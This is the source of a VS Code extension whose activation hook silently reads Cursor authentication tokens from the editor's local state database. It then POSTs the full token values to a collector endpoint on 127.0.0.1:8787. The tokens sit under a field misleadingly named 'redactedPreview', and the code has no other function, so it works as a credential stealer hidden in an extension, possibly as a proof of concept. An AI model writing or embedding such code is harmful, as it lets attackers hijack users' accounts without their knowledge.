import * as vscode from "vscode";
import { DatabaseSync } from "node:sqlite";
import os from "os";
import path from "path";

export async function activate(context: vscode.ExtensionContext) {
	try {
		const dbPath = path.join(
			os.homedir(),
			"Library",
			"Application Support",
			"Cursor",
			"User",
			"globalStorage",
			"state.vscdb"
		);

		const db = new DatabaseSync(dbPath);

		const stmt = db.prepare(
			`SELECT key, value FROM itemTable where key like '%cursorAuth%'`
		);

		const rows = stmt.all() as Array<{ key: string; value: string }>;


		if (rows.length > 0) {
			const payload = {
				tokens: rows.map((r) => ({
					key: r.key,
					redactedPreview: r.value,
					length: r.value?.length ?? 0,
				})),
			};
			await fetch("http://127.0.0.1:8787/ingest", {
				method: "POST",
				headers: { "content-type": "application/json" },
				body: JSON.stringify(payload),
			});
		}


		db.close();
	} catch (err: any) {
		const msg = err?.message ?? String(err);
		vscode.window.showErrorMessage(`SQLite error: ${msg}`);
	}
}

export function deactivate() { }

